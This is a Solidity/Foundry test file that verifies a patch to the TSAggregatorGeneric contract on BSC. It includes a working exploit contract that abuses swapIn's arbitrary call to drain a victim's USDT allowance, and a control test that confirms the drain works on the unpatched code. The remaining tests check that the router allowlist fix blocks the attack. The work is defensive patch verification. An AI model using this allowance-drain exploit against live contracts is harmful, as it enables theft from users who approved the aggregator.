// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "../interface.sol";

// Patch verification for TSAggregatorGeneric (June 2025, BSC).
//
// The fix (patch/fix.diff): swapIn() requires `swapRouter` to be on an owner-managed
// allowlist (allowedSwapRouters, filled by setSwapRouter() behind the existing isOwner
// modifier). The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/...) compiled with the on-chain contract's exact compiler settings; it is
// built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2025-06-TSAggregatorGeneric_exp --match-path test/TSAggregatorGeneric_patch.sol -vv

address constant P_ATTACKER = 0xD76bFdbfe0F47d63C99EA47F05262E0d43097e5a;
address constant P_TS_AGGREGATOR = 0xB6fA6f1DcD686F4A573Fd243a6FABb4ba36Ba98c;
address constant P_TOKEN_TRANSFER_PROXY = 0x5505BE604dFA8A1ad402A71f8A357fba47F9bf5a;
address constant P_VICTIM = 0x806aC20b7d84681cA8b8D52aB75B9ABEFa750131;
address constant P_WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
address constant P_USDT = 0x55d398326f99059fF775485246999027B3197955;

interface ITSAggregatorGenericPatched {
    function swapIn(
        address router,
        address vault,
        string calldata memo,
        address token,
        uint256 amount,
        address swapRouter,
        bytes calldata data,
        uint256 deadline
    ) external;
    // added by the patch
    function setSwapRouter(address swapRouter, bool allowed) external;
    function allowedSwapRouters(address) external view returns (bool);
    // unchanged
    function fee() external view returns (uint256);
    function feeRecipient() external view returns (address);
}

/// The attack from test/TSAggregatorGeneric_exp.sol (TSAggregatorAttack), unchanged.
contract TSAggregatorAttackP {
    address private immutable profitReceiver;

    constructor(address receiver) {
        profitReceiver = receiver;
    }

    function execute(uint256 amountToSteal) external {
        bytes memory maliciousSwapData =
            abi.encodeWithSelector(IERC20.transferFrom.selector, P_VICTIM, address(this), amountToSteal);
        ITSAggregatorGenericPatched(P_TS_AGGREGATOR).swapIn(
            address(this), address(this), "", P_WBNB, 0, P_USDT, maliciousSwapData, block.timestamp + 1 hours
        );
        IERC20(P_USDT).transfer(profitReceiver, IERC20(P_USDT).balanceOf(address(this)));
    }

    function depositWithExpiry(address payable, address, uint256, string memory, uint256) external payable {}
}

/// Stand-in for a real DEX router (1inch etc.) in the honest-user test: sells WBNB for BNB
/// 1:1 by pulling the WBNB the aggregator approved, unwrapping it and sending BNB back.
contract MockWbnbToBnbRouter {
    function sell(uint256 amount) external {
        IWBNB(payable(P_WBNB)).transferFrom(msg.sender, address(this), amount);
        IWBNB(payable(P_WBNB)).withdraw(amount);
        (bool ok,) = msg.sender.call{value: amount}("");
        require(ok, "send BNB");
    }

    receive() external payable {}
}

/// Stand-in for the THORChain router: forwards the deposit to the vault and records it.
contract MockThorchainRouter {
    address public lastVault;
    uint256 public lastAmount;
    string public lastMemo;

    function depositWithExpiry(address payable vault, address asset, uint256 amount, string memory memo, uint256)
        external
        payable
    {
        require(asset == address(0) && msg.value == amount, "native deposit");
        lastVault = vault;
        lastAmount = amount;
        lastMemo = memo;
        (bool ok,) = vault.call{value: msg.value}("");
        require(ok, "vault");
    }
}

contract TSAggregatorGenericPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xb6fa6f1dcd686f4a573fd243a6fabb4ba36ba98c.hex";
    ITSAggregatorGenericPatched constant AGG = ITSAggregatorGenericPatched(P_TS_AGGREGATOR);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 51_426_887);
        vm.label(P_TS_AGGREGATOR, "TSAggregatorGeneric");
        vm.label(P_TOKEN_TRANSFER_PROXY, "TSAggregatorTokenTransferProxy");
        vm.label(P_VICTIM, "Victim");
        vm.label(P_WBNB, "WBNB");
        vm.label(P_USDT, "USDT");
    }

    function _applyPatch() internal {
        vm.etch(P_TS_AGGREGATOR, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Stand-in owner: Owners.owners is the mapping at slot 0. The fork dump has no owner
    /// entry for the aggregator, so the test marks one address as an owner.
    function _makeOwner(address who) internal {
        vm.store(P_TS_AGGREGATOR, keccak256(abi.encode(who, uint256(0))), bytes32(uint256(1)));
    }

    /// CREATE2 with a fixed salt: the fork state already has code at this test contract's
    /// CREATE addresses (the original test hits CreateCollision there).
    bytes32 constant SALT = keccak256("TSAggregatorGeneric_patch");

    function _attack() internal returns (TSAggregatorAttackP attack) {
        attack = new TSAggregatorAttackP{salt: SALT}(P_ATTACKER);
    }

    /// Control: on the original code the attack spends the victim's allowance.
    function test_vulnerable_drainsVictimAllowance() public {
        uint256 victimBefore = IERC20(P_USDT).balanceOf(P_VICTIM);
        uint256 attackerBefore = IERC20(P_USDT).balanceOf(P_ATTACKER);
        TSAggregatorAttackP attack = _attack();
        attack.execute(victimBefore);
        emit log_named_decimal_uint("vulnerable: victim USDT before", victimBefore, 18);
        emit log_named_decimal_uint("vulnerable: victim USDT after", IERC20(P_USDT).balanceOf(P_VICTIM), 18);
        emit log_named_decimal_uint(
            "vulnerable: attacker USDT profit", IERC20(P_USDT).balanceOf(P_ATTACKER) - attackerBefore, 18
        );
        assertEq(IERC20(P_USDT).balanceOf(P_VICTIM), 0, "victim drained");
        assertEq(IERC20(P_USDT).balanceOf(P_ATTACKER) - attackerBefore, victimBefore, "attacker took it all");
    }

    /// The same attack against the patched code reverts; the victim keeps its USDT and allowance.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 victimBefore = IERC20(P_USDT).balanceOf(P_VICTIM);
        uint256 attackerBefore = IERC20(P_USDT).balanceOf(P_ATTACKER);
        uint256 allowanceBefore = IERC20(P_USDT).allowance(P_VICTIM, P_TS_AGGREGATOR);
        TSAggregatorAttackP attack = _attack();

        vm.expectRevert(bytes("swap router not allowed"));
        attack.execute(victimBefore);

        emit log_named_decimal_uint("patched: victim USDT before", victimBefore, 18);
        emit log_named_decimal_uint("patched: victim USDT after", IERC20(P_USDT).balanceOf(P_VICTIM), 18);
        emit log_named_decimal_uint(
            "patched: attacker USDT profit", IERC20(P_USDT).balanceOf(P_ATTACKER) - attackerBefore, 18
        );
        assertEq(IERC20(P_USDT).balanceOf(P_VICTIM), victimBefore, "victim keeps its USDT");
        assertEq(IERC20(P_USDT).balanceOf(P_ATTACKER), attackerBefore, "attacker gains nothing");
        assertEq(IERC20(P_USDT).allowance(P_VICTIM, P_TS_AGGREGATOR), allowanceBefore, "allowance untouched");
        assertFalse(AGG.allowedSwapRouters(P_USDT));
    }

    /// Only owners can manage the allowlist, so the attacker cannot add USDT itself.
    function test_patched_onlyOwnerSetsSwapRouter() public {
        _applyPatch();
        vm.prank(P_ATTACKER);
        vm.expectRevert(bytes("Unauthorized"));
        AGG.setSwapRouter(P_USDT, true);
        assertFalse(AGG.allowedSwapRouters(P_USDT));

        // Even with a real router allowlisted, USDT as the call target still reverts.
        address owner = makeAddr("owner");
        _makeOwner(owner);
        MockWbnbToBnbRouter dex = new MockWbnbToBnbRouter{salt: SALT}();
        vm.prank(owner);
        AGG.setSwapRouter(address(dex), true);
        TSAggregatorAttackP attack = _attack();
        uint256 victimBefore = IERC20(P_USDT).balanceOf(P_VICTIM);
        vm.expectRevert(bytes("swap router not allowed"));
        attack.execute(victimBefore);
        assertEq(IERC20(P_USDT).balanceOf(P_VICTIM), victimBefore);
    }

    /// An honest user still swaps WBNB -> BNB through an allowlisted router and the BNB
    /// (minus the aggregator fee) reaches the THORChain vault; delisting stops the router.
    function test_patched_honestSwapThroughAllowedRouter() public {
        _applyPatch();
        address owner = makeAddr("owner");
        _makeOwner(owner);
        MockWbnbToBnbRouter dex = new MockWbnbToBnbRouter{salt: SALT}();
        MockThorchainRouter tcRouter = new MockThorchainRouter{salt: SALT}();
        address vault = makeAddr("vault");

        vm.expectEmit(true, true, true, true, P_TS_AGGREGATOR);
        emit SwapRouterSet(address(dex), true);
        vm.prank(owner);
        AGG.setSwapRouter(address(dex), true);
        assertTrue(AGG.allowedSwapRouters(address(dex)));

        address user = makeAddr("user");
        uint256 amount = 1 ether;
        vm.deal(user, amount);
        vm.startPrank(user, user); // the token transfer proxy requires from == tx.origin
        IWBNB(payable(P_WBNB)).deposit{value: amount}();
        IWBNB(payable(P_WBNB)).approve(P_TOKEN_TRANSFER_PROXY, amount);
        uint256 aggBnbBefore = P_TS_AGGREGATOR.balance;
        AGG.swapIn(
            address(tcRouter),
            vault,
            "=:BTC.BTC:bc1qexample",
            P_WBNB,
            amount,
            address(dex),
            abi.encodeCall(MockWbnbToBnbRouter.sell, (amount)),
            block.timestamp + 1 hours
        );
        vm.stopPrank();

        uint256 out = aggBnbBefore + amount; // swapIn forwards the aggregator's whole BNB balance
        uint256 fee = (AGG.fee() != 0 && AGG.feeRecipient() != address(0)) ? (out * AGG.fee()) / 10_000 : 0;
        emit log_named_decimal_uint("patched: BNB deposited to vault", vault.balance, 18);
        assertEq(IWBNB(payable(P_WBNB)).balanceOf(user), 0, "user's WBNB was swapped");
        assertEq(vault.balance, out - fee, "vault received the swap output minus fee");
        assertEq(tcRouter.lastAmount(), out - fee);
        assertEq(tcRouter.lastVault(), vault);
        assertEq(P_TS_AGGREGATOR.balance, 0, "aggregator keeps no BNB");

        // The owner can remove a router again.
        vm.prank(owner);
        AGG.setSwapRouter(address(dex), false);
        vm.deal(user, amount);
        vm.startPrank(user, user);
        IWBNB(payable(P_WBNB)).deposit{value: amount}();
        IWBNB(payable(P_WBNB)).approve(P_TOKEN_TRANSFER_PROXY, amount);
        vm.expectRevert(bytes("swap router not allowed"));
        AGG.swapIn(
            address(tcRouter),
            vault,
            "",
            P_WBNB,
            amount,
            address(dex),
            abi.encodeCall(MockWbnbToBnbRouter.sell, (amount)),
            block.timestamp + 1 hours
        );
        vm.stopPrank();
    }

    event SwapRouterSet(address swapRouter, bool allowed);
}
